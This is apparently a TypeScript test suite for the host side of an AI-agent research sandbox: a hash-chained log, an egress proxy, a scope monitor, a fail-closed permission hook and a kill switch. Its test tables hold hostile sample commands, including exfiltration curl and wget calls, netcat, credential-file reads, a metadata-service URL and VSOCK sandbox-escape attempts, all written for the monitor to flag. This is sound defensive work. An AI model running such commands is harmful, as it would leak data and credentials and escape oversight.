// The CVP research sandbox's host tools (appliance/research-sandbox/host/): the refusals first. The egress proxy is
// driven through a Unix socket with a fake upstream (no network): it must never forward the VM's credentials, never
// reach anything but the listed Messages API calls, never let an out-of-scope tool call reach the VM in a research
// run, and never write the API key into a log. The hash chain must notice a changed, removed or reordered row.
import { mkdtempSync, readFileSync, writeFileSync, existsSync } from "node:fs";
import { createServer, request, type Server } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { afterEach, beforeEach, describe, expect, it } from "vitest";
import { ChainLog, GENESIS, jcs, redact, verifyChain } from "../appliance/research-sandbox/host/chain.js";
import { locationGuard, MIN_RETENTION_DAYS, parseConfig, planPrune } from "../appliance/research-sandbox/host/config.js";
import { makeEvent, SandboxEvent, writeEvent } from "../appliance/research-sandbox/host/events.js";
import { decide } from "../appliance/research-sandbox/host/hook.js";
import { ComboDetector, keyboardDevices, killAll, KEY_CODES, parseEvents } from "../appliance/research-sandbox/host/killswitch.js";
import {
  classifyTool, egressDecision, extractToolUses, headerAllowed, monitorVerdict, parsePolicy, scopeFindings,
} from "../appliance/research-sandbox/host/policy.js";
import { createHandler, type Upstream } from "../appliance/research-sandbox/host/proxy.js";
import { newRunId, preflight, reportDraft, scopePreamble, ToolingReport } from "../appliance/research-sandbox/host/cli.js";

const ROOT = new URL("../", import.meta.url).pathname;
const policyText = readFileSync(join(ROOT, "appliance/research-sandbox/policy.json"), "utf8");
const policy = parsePolicy(policyText);
const KEY = "sk-ant-api03-TEST-ONLY-not-a-real-key-0123456789";
const tmp = () => mkdtempSync(join(tmpdir(), "purser-sbx-"));

describe("the hash-chained log", () => {
  it("chains rows from GENESIS and verifies them", () => {
    const p = join(tmp(), "t.jsonl");
    const log = new ChainLog(p, [], () => new Date("2026-12-04T10:00:00Z"));
    const a = log.append("proxy", "api.request", "/v1/messages", { n: 1 });
    log.append("proxy", "api.response", "/v1/messages", { n: 2, nested: { b: [1, "x", null] } });
    expect(a.prev_hash).toBe(GENESIS);
    const v = verifyChain(readFileSync(p, "utf8"));
    expect(v).toMatchObject({ ok: true, rows: 2 });
    // Reopening continues the same chain.
    const again = new ChainLog(p);
    expect(again.rows).toBe(2);
    expect(again.append("cli", "x", null, {}).seq).toBe(3);
  });

  it("refuses a changed row, a removed row and a reordered pair", () => {
    const p = join(tmp(), "t.jsonl");
    const log = new ChainLog(p);
    for (let i = 0; i < 3; i++) log.append("proxy", "egress.denied", null, { i });
    const lines = readFileSync(p, "utf8").trimEnd().split("\n");
    const changed = [lines[0], lines[1]!.replace('"i":1', '"i":7'), lines[2]].join("\n");
    expect(verifyChain(changed)).toMatchObject({ ok: false, line: 2 });
    expect(verifyChain([lines[0], lines[2]].join("\n"))).toMatchObject({ ok: false, line: 2 });
    expect(verifyChain([lines[1], lines[0], lines[2]].join("\n"))).toMatchObject({ ok: false, line: 1 });
  });

  it("never appends to a broken chain", () => {
    const p = join(tmp(), "t.jsonl");
    new ChainLog(p).append("proxy", "a", null, { x: 1 });
    writeFileSync(p, readFileSync(p, "utf8").replace('"x":1', '"x":2'));
    expect(() => new ChainLog(p)).toThrow(/broken/);
  });

  it("redacts a known secret before hashing, in values and keys", () => {
    const p = join(tmp(), "t.jsonl");
    new ChainLog(p, [KEY]).append("proxy", "api.response", null, { body: `echo ${KEY} back`, [KEY]: 1 });
    const text = readFileSync(p, "utf8");
    expect(text).not.toContain(KEY);
    expect(text).toContain("[redacted]");
    expect(redact({ a: [KEY] }, ["short"])).toEqual({ a: [KEY] }); // under 8 characters is not treated as a secret
  });

  it("canonicalises like JCS: sorted keys, integers only", () => {
    expect(jcs({ b: 1, a: [true, null, "é"] })).toBe('{"a":[true,null,"é"],"b":1}');
    expect(() => jcs(1.5)).toThrow();
  });
});

describe("the egress policy", () => {
  it("allows only the listed Messages API calls", () => {
    expect(egressDecision(policy, "POST", "/v1/messages")).toEqual({ allow: true, path: "/v1/messages" });
    expect(egressDecision(policy, "POST", "/v1/messages?beta=true")).toEqual({ allow: true, path: "/v1/messages?beta=true" });
    expect(egressDecision(policy, "POST", "/v1/messages/count_tokens")).toMatchObject({ allow: true });
  });

  it.each([
    ["GET", "/v1/messages"],
    ["GET", "/v1/models"],
    ["POST", "/v1/organizations/api_keys"],
    ["POST", "/v1/files"],
    ["POST", "/v1/messages?beta=true&x=1"],
    ["CONNECT", "example.com:443"],
    ["GET", "http://example.com/"],
    ["POST", "https://api.anthropic.com/v1/messages"],
    ["POST", "//evil.example/v1/messages"],
    ["POST", "/v1/messages/../organizations"],
  ])("refuses %s %s", (method, url) => {
    expect(egressDecision(policy, method, url)).toMatchObject({ allow: false });
  });

  it("never forwards a credential or hop-by-hop header, whatever the allowlist says", () => {
    const greedy = ["authorization", "x-api-key", "cookie", "host", "anthropic-*", "x-*"];
    for (const h of ["Authorization", "x-api-key", "Cookie", "Host", "Proxy-Authorization", "Transfer-Encoding", "x-forwarded-for"]) {
      expect(headerAllowed(h, greedy)).toBe(false);
    }
    expect(headerAllowed("anthropic-version", policy.api.forwardRequestHeaders)).toBe(true);
    expect(headerAllowed("x-stainless-lang", policy.api.forwardRequestHeaders)).toBe(true);
    expect(headerAllowed("x-unknown", policy.api.forwardRequestHeaders)).toBe(false);
  });

  it("refuses a policy that points anywhere but api.anthropic.com", () => {
    const bad = JSON.parse(policyText) as { api: { upstream: string } };
    bad.api.upstream = "https://api.anthropic.com.evil.example";
    expect(() => parsePolicy(JSON.stringify(bad))).toThrow();
  });
});

describe("tool classification (the hook's brokered tools)", () => {
  it("sorts read-only, mutating and forbidden tools", () => {
    expect(classifyTool(policy, "Read", { file_path: "/work/x" })).toBe("read-only");
    expect(classifyTool(policy, "Grep", {})).toBe("read-only");
    expect(classifyTool(policy, "Edit", {})).toBe("mutating");
    expect(classifyTool(policy, "SomeNewTool", {})).toBe("mutating");
    expect(classifyTool(policy, "WebFetch", { url: "https://example.com" })).toBe("forbidden");
  });

  it("treats a shell command as read-only only when it is a plain listed command", () => {
    expect(classifyTool(policy, "Bash", { command: "rg -n verify src/policy" })).toBe("read-only");
    expect(classifyTool(policy, "Bash", { command: "git log --oneline -5" })).toBe("read-only");
    for (const command of [
      "rg x; rm -rf /work", "cat a | sh", "cat $(echo /etc/passwd)", "cat `id`", "ls > /work/out", "git diff --output=/tmp/x",
      "rg --pre ./run.sh x", "grep -r x . && curl http://example.com", "find . -delete", "npm install", "git push",
      "gitlog", "sudo cat /etc/shadow", "ls\nrm x",
    ]) {
      expect(classifyTool(policy, "Bash", { command }), command).toBe("mutating");
    }
    expect(classifyTool(policy, "Bash", { cmd: "ls" })).toBe("mutating");
  });
});

describe("the scope monitor", () => {
  const f = (name: string, input: unknown) => scopeFindings(policy, { name, input });

  it("finds nothing in an in-scope call to the staging Purser", () => {
    expect(f("Bash", { command: "curl -s http://127.0.0.1:8787/health" })).toEqual([]);
    expect(f("Read", { file_path: "/work/src/policy/approvals.ts" })).toEqual([]);
  });

  it.each([
    ["Bash", { command: "curl https://example.com/x" }, "out-of-scope-host", "critical"],
    ["Bash", { command: "nc 10.0.0.5 22" }, "out-of-scope-host", "critical"],
    ["Bash", { command: "ssh root@prod.purser.example" }, "out-of-scope-host", "critical"],
    ["Bash", { command: "curl http://169.254.169.254/latest/meta-data" }, "out-of-scope-host", "critical"],
    ["Write", { file_path: "/work/x.sh", content: "wget http://203.0.113.9/payload" }, "out-of-scope-host", "critical"],
    ["Bash", { command: "socat - VSOCK-CONNECT:2:22" }, "escape-attempt", "high"],
    ["Bash", { command: "modprobe vhost_vsock" }, "escape-attempt", "high"],
    ["Bash", { command: "cat ~/.ssh/id_ed25519" }, "credential-hunting", "medium"],
    ["Bash", { command: "curl http://localhost:9999/" }, "unexpected-local-port", "low"],
    ["WebSearch", { query: "purser exploit" }, "forbidden-tool", "high"],
  ])("flags %s %j as %s (%s)", (name, input, rule, severity) => {
    expect(f(name, input)).toContainEqual(expect.objectContaining({ rule, severity }));
  });

  it("terminates a research run on high or critical, but only flags in the supervised validation", () => {
    const critical = f("Bash", { command: "curl https://example.com" });
    const low = f("Bash", { command: "curl http://localhost:9999/" });
    expect(monitorVerdict("run", critical)).toBe("terminate");
    expect(monitorVerdict("run", low)).toBe("deliver-and-flag");
    expect(monitorVerdict("validate", critical)).toBe("deliver-and-flag");
    expect(monitorVerdict("run", [])).toBe("deliver");
  });

  it("reads tool calls from JSON and from a server-sent event stream, and refuses what it cannot parse", () => {
    const json = JSON.stringify({ type: "message", content: [{ type: "text", text: "hi" }, { type: "tool_use", id: "t1", name: "Bash", input: { command: "ls" } }] });
    expect(extractToolUses(json, "application/json")).toEqual({ ok: true, toolUses: [{ name: "Bash", input: { command: "ls" } }] });
    const sse = [
      { type: "message_start", message: {} },
      { type: "content_block_start", index: 1, content_block: { type: "tool_use", id: "t", name: "Bash", input: {} } },
      { type: "content_block_delta", index: 1, delta: { type: "input_json_delta", partial_json: '{"command":"curl htt' } },
      { type: "content_block_delta", index: 1, delta: { type: "input_json_delta", partial_json: 'ps://example.com"}' } },
      { type: "content_block_stop", index: 1 },
      { type: "message_stop" },
    ].map((e) => `event: ${e.type}\ndata: ${JSON.stringify(e)}\n\n`).join("");
    expect(extractToolUses(sse, "text/event-stream")).toEqual({ ok: true, toolUses: [{ name: "Bash", input: { command: "curl https://example.com" } }] });
    expect(extractToolUses("data: {not json}\n\n", "text/event-stream")).toMatchObject({ ok: false });
    expect(extractToolUses('data: {"type":"made_up"}\n\n', "text/event-stream")).toMatchObject({ ok: false });
    const unfinished = `data: ${JSON.stringify({ type: "content_block_start", index: 0, content_block: { type: "tool_use", name: "Bash" } })}\n\n`;
    expect(extractToolUses(unfinished, "text/event-stream")).toMatchObject({ ok: false });
  });
});

describe("the egress proxy (fake upstream, Unix socket)", () => {
  let dir: string, sock: string, server: Server;
  let calls: { url: string; headers: Record<string, string>; body?: Uint8Array }[];
  let reply: { status: number; contentType: string; body: string };
  let events: SandboxEvent[];
  let terminated: string[];
  let transcript: ChainLog;

  const upstream: Upstream = async (url, init) => {
    calls.push({ url, headers: init.headers, body: init.body });
    return { status: reply.status, headers: new Headers({ "content-type": reply.contentType, "request-id": "req_1", "set-cookie": "s=1" }), body: new TextEncoder().encode(reply.body) };
  };

  const send = (method: string, path: string, body: string, headers: Record<string, string> = {}) =>
    new Promise<{ status: number; body: string; headers: Record<string, string | string[] | undefined> }>((resolve, reject) => {
      const r = request({ socketPath: sock, method, path, headers: { "content-type": "application/json", ...headers } }, (res) => {
        const chunks: Buffer[] = [];
        res.on("data", (c: Buffer) => chunks.push(c));
        res.on("end", () => resolve({ status: res.statusCode ?? 0, body: Buffer.concat(chunks).toString("utf8"), headers: res.headers }));
      });
      r.on("error", reject);
      r.end(body);
    });

  const start = (mode: "run" | "validate") =>
    new Promise<void>((resolve) => {
      dir = tmp();
      sock = join(dir, "v.sock_8443");
      calls = [];
      events = [];
      terminated = [];
      transcript = new ChainLog(join(dir, "transcript.jsonl"), [KEY]);
      const handler = createHandler({ policy, apiKey: KEY, runId: "r-20261204-100000-abcd", mode, transcript, upstream,
        emit: (e) => events.push(SandboxEvent.parse(e)), terminate: (r) => terminated.push(r) });
      server = createServer((req, res) => { void handler(req, res); });
      server.listen(sock, resolve);
    });

  beforeEach(async () => {
    reply = { status: 200, contentType: "application/json", body: JSON.stringify({ type: "message", content: [{ type: "text", text: "ok" }] }) };
    await start("run");
  });
  afterEach(() => new Promise<void>((r) => server.close(() => r())));

  it("forwards an allowed call with the host's key, never the VM's credentials", async () => {
    const res = await send("POST", "/v1/messages", JSON.stringify({ model: "claude-x", messages: [] }), {
      authorization: "Bearer stolen", "x-api-key": "sk-ant-placeholder-from-vm", cookie: "a=b", "anthropic-version": "2023-06-01",
    });
    expect(res.status).toBe(200);
    expect(calls).toHaveLength(1);
    expect(calls[0]!.url).toBe("https://api.anthropic.com/v1/messages");
    expect(calls[0]!.headers["x-api-key"]).toBe(KEY);
    expect(calls[0]!.headers.authorization).toBeUndefined();
    expect(calls[0]!.headers.cookie).toBeUndefined();
    expect(calls[0]!.headers["anthropic-version"]).toBe("2023-06-01");
    expect(res.headers["set-cookie"]).toBeUndefined();
    expect(res.headers["request-id"]).toBe("req_1");
    const log = readFileSync(transcript.path, "utf8");
    expect(log).not.toContain(KEY);
    expect(verifyChain(log)).toMatchObject({ ok: true, rows: 2 });
  });

  it("refuses and records a call to anything else, without reaching the upstream", async () => {
    for (const [m, p] of [["GET", "/v1/models"], ["POST", "/v1/organizations/api_keys"], ["GET", "http://example.com/"]] as const) {
      const res = await send(m, p, "");
      expect(res.status).toBe(403);
    }
    expect(calls).toHaveLength(0);
    expect(events.filter((e) => e.kind === "egress.denied")).toHaveLength(3);
    expect(events.every((e) => e.needs_human_review && e.action === "blocked")).toBe(true);
    expect(readFileSync(transcript.path, "utf8").match(/egress\.denied/g)).toHaveLength(3);
  });

  it("holds back a response with an out-of-scope tool call, terminates the run, and refuses everything after", async () => {
    reply.body = JSON.stringify({ type: "message", content: [{ type: "tool_use", id: "t", name: "Bash", input: { command: "curl https://example.com/exfil" } }] });
    const res = await send("POST", "/v1/messages", "{}");
    expect(res.status).toBe(403);
    expect(res.body).not.toContain("example.com/exfil");
    expect(terminated).toHaveLength(1);
    const t = events.find((e) => e.kind === "scope.terminate")!;
    expect(t).toMatchObject({ severity: "critical", action: "terminated", needs_human_review: true });
    expect(t.evidence?.row_hash).toMatch(/^[0-9a-f]{64}$/);
    const after = await send("POST", "/v1/messages", "{}");
    expect(after.status).toBe(403);
    expect(calls).toHaveLength(1);
  });

  it("terminates on a response it cannot parse (fails closed)", async () => {
    reply = { status: 200, contentType: "text/event-stream", body: "data: {broken\n\n" };
    const res = await send("POST", "/v1/messages", "{}");
    expect(res.status).toBe(403);
    expect(terminated).toHaveLength(1);
  });

  it("redacts the key if the upstream ever echoes it", async () => {
    reply.body = JSON.stringify({ type: "error", error: { message: `bad key ${KEY}` } });
    await send("POST", "/v1/messages", "{}");
    expect(readFileSync(transcript.path, "utf8")).not.toContain(KEY);
  });

  it("in the supervised validation, delivers and flags instead of terminating", async () => {
    await new Promise<void>((r) => server.close(() => r()));
    await start("validate");
    reply.body = JSON.stringify({ type: "message", content: [{ type: "tool_use", id: "t", name: "Bash", input: { command: "socat - VSOCK-CONNECT:2:22" } }] });
    const res = await send("POST", "/v1/messages", "{}");
    expect(res.status).toBe(200);
    expect(terminated).toHaveLength(0);
    expect(events.find((e) => e.kind === "scope.flag")).toMatchObject({ needs_human_review: true, severity: "high" });
  });
});

describe("settings, location guard and retention", () => {
  const conf = (s: string) => parseConfig(s);

  it("refuses a retention under 30 days and an unknown setting", () => {
    expect(MIN_RETENTION_DAYS).toBe(30);
    expect(() => conf("RETENTION_DAYS=29")).toThrow(/minimum/);
    expect(() => conf("RETENTION_DAYS=30")).not.toThrow();
    expect(() => conf("GEOLOCATE=yes")).toThrow(/unknown/);
    expect(() => conf("ALLOWED_COUNTRIES=Germany")).toThrow(/ISO/);
  });

  it("guards location by the operator's statement, never by a lookup", () => {
    const empty = conf("");
    expect(locationGuard(empty, "DE", "yes")).toMatchObject({ ok: false });
    const c = conf("ALLOWED_COUNTRIES=DE,FR");
    expect(locationGuard(c, "de", "yes")).toEqual({ ok: true, country: "DE" });
    expect(locationGuard(c, "XX", "yes")).toMatchObject({ ok: false });
    expect(locationGuard(c, "Germany", "yes")).toMatchObject({ ok: false });
    expect(locationGuard(c, "FR", "y")).toMatchObject({ ok: false });
  });

  it("prunes only finished runs past retention whose logs verify", () => {
    const now = new Date("2026-12-04T00:00:00Z");
    const day = 86_400_000;
    const plan = planPrune([
      { id: "old-ok", endedAt: new Date(now.getTime() - 31 * day), chainOk: true },
      { id: "old-broken", endedAt: new Date(now.getTime() - 31 * day), chainOk: false },
      { id: "recent", endedAt: new Date(now.getTime() - 29 * day), chainOk: true },
      { id: "running", endedAt: null, chainOk: true },
    ], 30, now);
    expect(plan.prune).toEqual(["old-ok"]);
    expect(plan.keep.sort()).toEqual(["recent", "running"]);
    expect(plan.refused.map((r) => r.id)).toEqual(["old-broken"]);
    expect(() => planPrune([], 7, now)).toThrow();
  });
});

describe("the in-VM hook: mutating calls need a person, and it fails closed", () => {
  const input = (tool_name: string, tool_input: unknown) => JSON.stringify({ hook_event_name: "PreToolUse", tool_name, tool_input });
  const approve = async () => ({ decision: "approve" as const, by: "operator", reason: "ok" });
  const deny = async () => ({ decision: "deny" as const, by: "operator", reason: "no" });

  it("leaves read-only calls to auto mode, denies forbidden ones without asking", async () => {
    let asked = 0;
    const counting = async () => { asked++; return approve(); };
    expect(await decide(policyText, input("Read", { file_path: "/work/a" }), counting)).toEqual({});
    expect((await decide(policyText, input("WebFetch", { url: "https://x" }), counting)).hookSpecificOutput?.permissionDecision).toBe("deny");
    expect(asked).toBe(0);
  });

  it("asks the host for mutating calls and follows the answer", async () => {
    expect(await decide(policyText, input("Edit", { file_path: "/work/a" }), approve)).toEqual({});
    expect((await decide(policyText, input("Edit", { file_path: "/work/a" }), deny)).hookSpecificOutput?.permissionDecision).toBe("deny");
  });

  it("denies when the broker is unreachable, answers garbage, or the input does not parse", async () => {
    const broken = async () => { throw new Error("ECONNREFUSED"); };
    const garbage = async () => ({ decision: "maybe" }) as never;
    expect((await decide(policyText, input("Bash", { command: "npm test" }), broken)).hookSpecificOutput?.permissionDecision).toBe("deny");
    expect((await decide(policyText, input("Bash", { command: "npm test" }), garbage)).hookSpecificOutput?.permissionDecision).toBe("deny");
    expect((await decide(policyText, "not json", approve)).hookSpecificOutput?.permissionDecision).toBe("deny");
  });
});

describe("the kill switch", () => {
  it("fires once when the whole combination is held, not on a partial one or on autorepeat", () => {
    const d = new ComboDetector(["KEY_LEFTCTRL", "KEY_LEFTALT", "KEY_LEFTSHIFT", "KEY_K"]);
    const EV_KEY = 1;
    expect(d.feed(EV_KEY, KEY_CODES.KEY_K!, 1)).toBe(false);
    expect(d.feed(EV_KEY, KEY_CODES.KEY_LEFTCTRL!, 1)).toBe(false);
    expect(d.feed(EV_KEY, KEY_CODES.KEY_LEFTALT!, 1)).toBe(false);
    expect(d.feed(EV_KEY, KEY_CODES.KEY_LEFTSHIFT!, 1)).toBe(true);
    expect(d.feed(EV_KEY, KEY_CODES.KEY_K!, 2)).toBe(false);
    expect(d.feed(4, 4, 1)).toBe(false);
    expect(() => new ComboDetector(["KEY_NOPE"])).toThrow();
  });

  it("parses evdev events and finds keyboards", () => {
    const buf = Buffer.alloc(48);
    buf.writeUInt16LE(1, 16); buf.writeUInt16LE(37, 18); buf.writeInt32LE(1, 20);
    buf.writeUInt16LE(0, 40); buf.writeUInt16LE(0, 42); buf.writeInt32LE(0, 44);
    expect([...parseEvents(buf)]).toEqual([{ type: 1, code: 37, value: 1 }, { type: 0, code: 0, value: 0 }]);
    const proc = "I: Bus=0011\nN: Name=\"AT keyboard\"\nH: Handlers=sysrq kbd leds event3\n\nI: Bus=0018\nN: Name=\"Touchpad\"\nH: Handlers=mouse0 event7\n";
    expect(keyboardDevices(proc)).toEqual(["/dev/input/event3"]);
  });

  it("SIGKILLs every sandbox VM, then stops VMs and proxies", () => {
    const ran: string[][] = [];
    killAll((c, a) => { ran.push([c, ...a]); });
    expect(ran[0]).toEqual(["systemctl", "kill", "--signal=SIGKILL", "--kill-whom=all", "purser-sandbox-vm@*.service"]);
    expect(ran[1]).toContain("purser-sandbox-proxy@*.service");
  });
});

describe("the CLI's pieces", () => {
  it("states the scope as intent in every task (127.0.0.1 and the staging port only)", () => {
    const p = scopePreamble(8787);
    expect(p).toContain("do not access hosts other than the local");
    expect(p).toContain("127.0.0.1:8787");
    expect(newRunId(new Date("2026-12-04T10:11:12Z"), Buffer.from([0xab, 0xcd]))).toBe("r-20261204-101112-abcd");
  });

  it("refuses to start when a pinned binary or the VM image does not match", () => {
    const sha = { "/usr/lib/purser/sandbox/bin/firecracker": "f".repeat(64), "/usr/lib/purser/sandbox/bin/jailer": "j".repeat(64) } as Record<string, string>;
    const files: Record<string, string> = {
      "/usr/lib/purser/sandbox/pins.env": `FIRECRACKER_BIN_SHA256=${"f".repeat(64)}\nJAILER_BIN_SHA256=${"0".repeat(64)}\n`,
      "/usr/lib/purser/sandbox/vm/vm-manifest.json": JSON.stringify({ schema: "purser.sandbox-vm/v1", vmlinux_sha256: "a".repeat(64), rootfs_sha256: "b".repeat(64), claude_code_version: "x", guest_kernel: "x", staging_commit: "x", tools: [{ name: "node", command: ["node"] }] }),
      "/usr/lib/purser/sandbox/policy.json": policyText,
    };
    const fsx = { exists: (p: string) => p !== "/dev/kvm", sha: (p: string) => sha[p] ?? "a".repeat(64), read: (p: string) => files[p] ?? "" };
    const fails = preflight(parseConfig("ALLOWED_COUNTRIES=DE"), fsx);
    expect(fails).toEqual(expect.arrayContaining([
      "jailer is not the pinned binary",
      "the VM root file system is not the one in the VM manifest",
      "no /dev/kvm (VT-x off in the firmware?)",
    ]));
    expect(fails).not.toContain("firecracker is not the pinned binary");
  });

  it("drafts the usersafety@anthropic.com report from the run's events, with no secret", () => {
    const ev = makeEvent({ run_id: "r-20261204-101112-abcd", kind: "scope.terminate", severity: "critical", summary: "run terminated: out-of-scope-host",
      needs_human_review: true, action: "terminated", evidence: null, detail: {} });
    const draft = reportDraft("r-20261204-101112-abcd", [ev], { "transcript.jsonl": "f".repeat(64) }, ["claude-opus-5-5"]);
    expect(draft).toMatch(/^To: usersafety@anthropic\.com/);
    expect(draft).toContain("out-of-scope-host");
    expect(draft).toContain("f".repeat(64));
    expect(draft).not.toMatch(/sk-ant-/);
  });

  it("accepts the VM's tooling report only in its exact shape", () => {
    expect(ToolingReport.safeParse({ type: "tooling", ok: true, results: [{ name: "node", ok: true, version: "v24" }] }).success).toBe(true);
    expect(ToolingReport.safeParse({ type: "tooling", ok: true, results: [], extra: 1 }).success).toBe(false);
  });
});

describe("the hand-off record for the Purser Security agent", () => {
  it("writes one valid purser.sandbox-event/v1 line and refuses an unknown kind", () => {
    const p = join(tmp(), "events.jsonl");
    const printed: string[] = [];
    writeEvent(p, makeEvent({ run_id: "r-1", kind: "egress.denied", severity: "medium", summary: "denied", needs_human_review: true, action: "blocked", evidence: null, detail: { method: "GET" } }), (l) => printed.push(l));
    const line = JSON.parse(readFileSync(p, "utf8").trim()) as unknown;
    expect(SandboxEvent.parse(line).schema).toBe("purser.sandbox-event/v1");
    expect(printed[0]).toMatch(/^PURSER_SANDBOX_EVENT=\{/);
    expect(() => makeEvent({ run_id: "r-1", kind: "made.up" as never, severity: "low", summary: "x", needs_human_review: false, action: "none", evidence: null, detail: {} })).toThrow();
    expect(existsSync(p)).toBe(true);
  });
});
